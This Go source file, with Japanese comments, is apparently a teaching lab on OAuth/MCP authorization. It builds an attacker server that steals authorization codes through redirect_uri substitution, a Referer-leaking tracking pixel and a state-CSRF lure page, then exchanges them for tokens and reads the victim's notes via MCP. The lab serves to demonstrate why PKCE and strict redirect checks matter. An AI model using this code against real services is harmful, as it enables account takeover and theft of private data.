// attacker は、別ホスト（attacker.localhost）に置く攻撃者ページ。
// claude.ai 風には似せない、むき出しの実験台。3つの穴ごとに道具を置く。
//
//	① redirect_uri：/steal を redirect_uri に差し替えたログイン URL を被害者に踏ませる。
//	   認可サーバーのワイルドカード照合がゆるいと、認可コードが /steal に届く。そのまま /token で換える。
//	② state       ：/trap?code=… が、攻撃者自身の認可コード入りの callback を被害者のブラウザに踏ませる。
//	③ PKCE        ：漏れた認可コード（/steal や Referer、手入力）を /token に投げる。PKCE があれば換わらない。
//
// 盗んだトークンで MCP サーバーの read_note を叩き、被害者のメモを読めるか（戦利品）まで見せる。
package main

import (
	"context"
	"encoding/base64"
	"encoding/json"
	"flag"
	"html/template"
	"io"
	"log"
	"net/http"
	"net/url"
	"strings"
	"sync"
	"time"

	"github.com/kou1046/advent2026-mcp-authz/days/12-09-break-pkce/internal/mcpclient"
)

type config struct {
	origin         string // 自分の外から見える URL（/steal の組み立てに使う）
	authorizeURL   string // ① のログイン URL を組み立てるため
	tokenURL       string // バックチャネルの /token
	clientID       string
	scope          string
	victimCallback string // 被害者クライアントの /callback（② の罠と ③ の既定の redirect_uri）
	victimPage     string // 被害者のメモ帳のトップ（ヘッダーの行き来リンク用）
	mcpURL         string
}

type captured struct {
	When     time.Time
	Source   string // "steal"（①）/ "referer"（③）
	Code     string
	Verifier string // plain のとき、Referer/ログから code と一緒に漏れた challenge（＝そのまま verifier になる）
}

type app struct {
	cfg config
	tpl *template.Template

	mu    sync.Mutex
	codes []captured
}

func main() {
	var cfg config
	addr := flag.String("addr", ":4000", "listen address")
	flag.StringVar(&cfg.origin, "origin", "", "attacker origin as the browser sees it, e.g. http://attacker.localhost:4000 (required)")
	flag.StringVar(&cfg.authorizeURL, "authorize-url", "", "Keycloak authorization endpoint (required)")
	flag.StringVar(&cfg.tokenURL, "token-url", "", "Keycloak token endpoint for the backchannel call (required)")
	flag.StringVar(&cfg.clientID, "client-id", "memo-client", "target client_id")
	flag.StringVar(&cfg.scope, "scope", "openid", "requested scope")
	flag.StringVar(&cfg.victimCallback, "victim-callback", "", "victim client's /callback (required)")
	flag.StringVar(&cfg.mcpURL, "mcp-url", "", "MCP server URL (required)")
	flag.Parse()
	for name, v := range map[string]string{"-origin": cfg.origin, "-authorize-url": cfg.authorizeURL, "-token-url": cfg.tokenURL, "-victim-callback": cfg.victimCallback, "-mcp-url": cfg.mcpURL} {
		if v == "" {
			log.Fatalf("%s is required", name)
		}
	}

	// 行き来リンク用に、被害者のメモ帳のトップ（/callback から末尾を取ったもの）を持っておく。
	cfg.victimPage = strings.TrimSuffix(cfg.victimCallback, "/callback")

	a := &app{cfg: cfg, tpl: template.Must(template.New("").Parse(templates))}
	mux := http.NewServeMux()
	mux.HandleFunc("/", a.dashboard)
	mux.HandleFunc("/steal", a.steal)
	mux.HandleFunc("/pixel", a.pixel)
	mux.HandleFunc("/trap", a.trap)
	mux.HandleFunc("/redeem", a.redeem)

	log.Printf("attacker page on %s (origin=%s)", *addr, cfg.origin)
	log.Fatal(http.ListenAndServe(*addr, mux))
}

// dashboard は、攻撃者が拾った認可コードの収集ログだけを見せる。
// 攻めの道具（①②③の罠）は被害者ページ（メモ帳）の攻撃者ゾーンに移したので、ここには置かない。
func (a *app) dashboard(w http.ResponseWriter, r *http.Request) {
	if r.URL.Path != "/" {
		http.NotFound(w, r)
		return
	}
	a.mu.Lock()
	codes := append([]captured(nil), a.codes...)
	a.mu.Unlock()

	a.render(w, "dashboard", map[string]any{
		"Codes":          codes,
		"VictimCallback": a.cfg.victimCallback,
	})
}

// steal は ① の着地点。redirect_uri としてここに認可コードが届いたら、拾って /token で換えてみる。
func (a *app) steal(w http.ResponseWriter, r *http.Request) {
	code := r.URL.Query().Get("code")
	if code == "" {
		a.render(w, "notice", map[string]any{"Title": "/steal に着地", "Msg": "code は付いていませんでした（redirect_uri が弾かれた？）。", "Query": r.URL.RawQuery})
		return
	}
	a.capture("steal", code, "")
	a.redeemAndShow(w, r, code, a.cfg.origin+"/steal", "", "① redirect_uri を差し替えて盗んだコード")
}

// pixel は ③ の Referer 漏れの受け皿。1x1 を返しつつ、Referer から認可コードを拾う。
// 攻撃者のサーバーログに Referer を丸ごと出す（＝ふつうのアクセスログに code が残る、を見せる）。
func (a *app) pixel(w http.ResponseWriter, r *http.Request) {
	// cc は、plain のときにクライアントが pixel に付けてくる「漏れた challenge」（＝verifier）。
	// /auth 側でも challenge が漏れた、を一画面で見せるための代役。
	cc := r.URL.Query().Get("cc")
	if ref := r.Referer(); ref != "" {
		log.Printf("[pixel] GET /pixel  Referer: %s", ref)
		if u, err := url.Parse(ref); err == nil {
			if code := u.Query().Get("code"); code != "" {
				if cc != "" {
					log.Printf("[pixel] ↑ Referer から code、cc から challenge(=verifier) を拾いました: code=%s cc=%s", code, cc)
				} else {
					log.Printf("[pixel] ↑ Referer から認可コードを拾いました: %s", code)
				}
				a.capture("referer", code, cc)
			}
		}
	}
	// 1x1 の透明 GIF。
	gif, _ := base64.StdEncoding.DecodeString("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
	w.Header().Set("Content-Type", "image/gif")
	w.Write(gif)
}

// trap は ② の罠。攻撃者自身の認可コードを入れた callback を、被害者のブラウザに踏ませる。
func (a *app) trap(w http.ResponseWriter, r *http.Request) {
	code := r.URL.Query().Get("code")
	link := a.cfg.victimCallback + "?code=" + url.QueryEscape(code) + "&state=mallory"
	a.render(w, "lure", map[string]any{
		"Link": link,
		"Note": "被害者のメモアプリの callback に、攻撃者の認可コード " + code + " を差し込むリンク（② state）",
	})
}

// redeem は ③ の手動版。漏れたコードを /token に投げる。
// code_verifier は普通は持っていないが、plain の足掻き（合言葉が漏れた前提）では渡せるようにする。
func (a *app) redeem(w http.ResponseWriter, r *http.Request) {
	r.ParseForm()
	code := r.FormValue("code")
	redirectURI := r.FormValue("redirect_uri")
	if redirectURI == "" {
		redirectURI = a.cfg.victimCallback
	}
	a.redeemAndShow(w, r, code, redirectURI, r.FormValue("code_verifier"), "盗んだ認可コード")
}

// redeemAndShow は、認可コードを /token で換え、通ればそのトークンで被害者のメモを読んで見せる。
// verifier が空でなければ code_verifier として添える（plain の足掻き用）。
func (a *app) redeemAndShow(w http.ResponseWriter, r *http.Request, code, redirectURI, verifier, label string) {
	form := url.Values{}
	form.Set("grant_type", "authorization_code")
	form.Set("code", code)
	form.Set("redirect_uri", redirectURI)
	form.Set("client_id", a.cfg.clientID)
	// 攻撃者は普通 code_verifier を持たない。PKCE(S256) があれば、ここで換わらないはず。
	// plain の足掻きでは、漏れた合言葉（＝challenge＝verifier）を添えて通す。
	if verifier != "" {
		form.Set("code_verifier", verifier)
	}

	tok, body, err := postToken(r.Context(), a.cfg.tokenURL, form)
	data := map[string]any{"Label": label, "Code": code, "RedirectURI": redirectURI, "TokenBody": body}
	if err != nil {
		data["Stopped"] = err.Error()
		a.render(w, "loot", data)
		return
	}
	data["Who"] = username(peekClaims(tok.AccessToken))
	// 戦利品：盗んだトークンで、被害者のメモを読む。
	if res, e := mcpclient.Call(r.Context(), a.cfg.mcpURL, tok.AccessToken, "read_note", map[string]any{}); e != nil {
		data["MCPError"] = e.Error()
	} else if res.IsError {
		data["MCPError"] = res.Text
	} else {
		data["Memos"] = res.Text
	}
	a.render(w, "loot", data)
}

func (a *app) capture(source, code, verifier string) {
	a.mu.Lock()
	a.codes = append([]captured{{When: time.Now(), Source: source, Code: code, Verifier: verifier}}, a.codes...)
	if len(a.codes) > 20 {
		a.codes = a.codes[:20]
	}
	a.mu.Unlock()
}

// --- helpers ---

type tokenResponse struct {
	AccessToken string `json:"access_token"`
}

func postToken(ctx context.Context, tokenURL string, form url.Values) (*tokenResponse, string, error) {
	req, _ := http.NewRequestWithContext(ctx, http.MethodPost, tokenURL, strings.NewReader(form.Encode()))
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	resp, err := (&http.Client{Timeout: 10 * time.Second}).Do(req)
	if err != nil {
		return nil, "", err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if resp.StatusCode/100 != 2 {
		return nil, string(raw), &tokenError{resp.Status}
	}
	var tr tokenResponse
	if err := json.Unmarshal(raw, &tr); err != nil {
		return nil, string(raw), err
	}
	return &tr, string(raw), nil
}

type tokenError struct{ status string }

func (e *tokenError) Error() string { return "/token は " + e.status + " で断った" }

func (a *app) render(w http.ResponseWriter, name string, data any) {
	// ヘッダーのメモ帳への行き来リンクは全ページ共通なので、ここでまとめて差し込む。
	if m, ok := data.(map[string]any); ok {
		if _, exists := m["MemoPage"]; !exists {
			m["MemoPage"] = a.cfg.victimPage
		}
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	if err := a.tpl.ExecuteTemplate(w, name, data); err != nil {
		log.Printf("template %s: %v", name, err)
	}
}

func peekClaims(token string) map[string]any {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil
	}
	payload, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil
	}
	var m map[string]any
	json.Unmarshal(payload, &m)
	return m
}

func username(claims map[string]any) string {
	if s, _ := claims["preferred_username"].(string); s != "" {
		return s
	}
	return "(不明)"
}

const templates = `
{{define "head"}}<!doctype html><html lang="ja"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>attacker.localhost</title>
<style>
 body{font-family:system-ui,sans-serif;max-width:720px;margin:2rem auto;padding:0 1rem;line-height:1.7;color:#222}
 h1{font-size:1.2rem;border-bottom:2px solid #c62828;padding-bottom:.3rem}
 h2{font-size:1rem;margin-top:1.6rem}
 a{color:#1a5fb4;word-break:break-all}
 .muted{color:#888;font-size:.85rem}
 pre{background:#f6f6f6;padding:.6rem;border-radius:4px;overflow:auto;font-size:.8rem;white-space:pre-wrap;word-break:break-all}
 .btn{display:inline-block;padding:.35rem .7rem;background:#c62828;color:#fff;border:none;border-radius:4px;text-decoration:none;cursor:pointer}
 input,textarea{width:100%;padding:.4rem;box-sizing:border-box;font-family:inherit}
 table{border-collapse:collapse;width:100%;font-size:.85rem}
 td,th{border:1px solid #ddd;padding:.3rem;text-align:left}
 .ok{color:#c62828;font-weight:bold}
 .stop{color:#2e7d32;font-weight:bold}
 .heist{background:#c62828;color:#fff;border-radius:8px;padding:1.1rem 1.3rem;margin:1.2rem 0;box-shadow:0 2px 10px rgba(198,40,40,.4)}
 .heist-big{font-size:1.9rem;font-weight:800;line-height:1.3;letter-spacing:.02em}
 .heist p{margin:.5rem 0 0;font-size:.95rem;color:#ffe0e0}
 .shield{background:#e8f5e9;border:1px solid #2e7d32;color:#2e7d32;border-radius:8px;padding:1.1rem 1.3rem;margin:1.2rem 0}
 .shield-big{font-size:1.5rem;font-weight:800}
 .loot-box{border:2px solid #c62828;border-radius:8px;padding:.3rem .8rem;margin:.6rem 0}
 .nav{text-align:right;margin:0 0 .4rem;font-size:.85rem}
</style></head><body>
{{if .MemoPage}}<p class="nav"><a href="{{.MemoPage}}">📝 メモ帳へ</a></p>{{end}}{{end}}
{{define "foot"}}</body></html>{{end}}

{{define "dashboard"}}{{template "head" .}}
<h1>🎭 攻撃者の収集ログ（attacker.localhost）</h1>
<p class="muted">攻めの道具は被害者のメモ帳（{{.VictimCallback}}）下部の「攻撃者ゾーン」に仕込んであります。ここは、そこで拾えた認可コードが流れてくるだけの受け皿です。</p>

<h2>拾った認可コード</h2>
<p class="muted">経路：<code>steal</code>＝① redirect_uri 差し替えの着地点 ／ <code>referer</code>＝Referer 漏れ（門前払い画面などから）。各行の「/token へ」で、そのコードをトークンに換えて被害者のメモを読みにいきます。<code>plain</code> のときは、challenge（＝verifier）も一緒に漏れてここに並び、「/token へ」が code と合言葉の両方を載せます。</p>
<table><tr><th>時刻</th><th>経路</th><th>code</th><th>合言葉（漏れた challenge）</th><th></th></tr>
{{range .Codes}}<tr><td>{{.When.Format "15:04:05"}}</td><td>{{.Source}}</td><td style="word-break:break-all">{{.Code}}</td>
<td style="word-break:break-all">{{if .Verifier}}<code>{{.Verifier}}</code>{{else}}<span class="muted">—（S256／なし）</span>{{end}}</td>
<td style="white-space:nowrap"><button class="btn" data-copy="{{.Code}}" onclick="navigator.clipboard.writeText(this.dataset.copy)">コピー</button>
<form method="post" action="/redeem" style="display:inline"><input type="hidden" name="code" value="{{.Code}}">{{if .Verifier}}<input type="hidden" name="code_verifier" value="{{.Verifier}}">{{end}}<button class="btn" type="submit">/token へ</button></form></td></tr>
{{else}}<tr><td colspan="5" class="muted">まだありません（ゾーンの罠が成立すると、ここに拾ったコードが並びます）</td></tr>{{end}}
</table>
{{template "foot" .}}{{end}}

{{define "lure"}}{{template "head" .}}
<h1>🎁 プレゼントが当たりました！</h1>
<p>こちらのリンクから受け取ってください。</p>
<p><a href="{{.Link}}">受け取る</a></p>
<p class="muted">（実体：{{.Note}}）</p>
{{template "foot" .}}{{end}}

{{define "notice"}}{{template "head" .}}
<h1>{{.Title}}</h1>
<p>{{.Msg}}</p>
{{if .Query}}<pre>{{.Query}}</pre>{{end}}
<p><a href="/">← 実験台へ</a></p>
{{template "foot" .}}{{end}}

{{define "loot"}}{{template "head" .}}
<h1>/token に投げてみた</h1>
<p class="muted">{{.Label}}：<code>{{.Code}}</code>（redirect_uri: {{.RedirectURI}}）</p>
{{if .Stopped}}
 <div class="shield">
  <div class="shield-big">🛡 盗めなかった</div>
  <p>{{.Stopped}}。PKCE があると、code_verifier を持っていない攻撃者はここで弾かれる。</p>
 </div>
{{else}}
 <div class="heist">
  <div class="heist-big">💀 攻撃者は {{.Who}} の token を盗みました</div>
  <p>認可コードがアクセストークンに換わりました。これで攻撃者は {{.Who}} になりすまし、メモを読み書きできます。</p>
 </div>
 {{if .MCPError}}<p>メモは読めなかった：{{.MCPError}}</p>
 {{else}}<h2>🏴 戦利品：{{.Who}} のメモ</h2><div class="loot-box"><pre>{{.Memos}}</pre></div>{{end}}
{{end}}
<h2>/token の応答</h2>
<pre>{{.TokenBody}}</pre>
<p><a href="/">← 実験台へ</a></p>
{{template "foot" .}}{{end}}
`
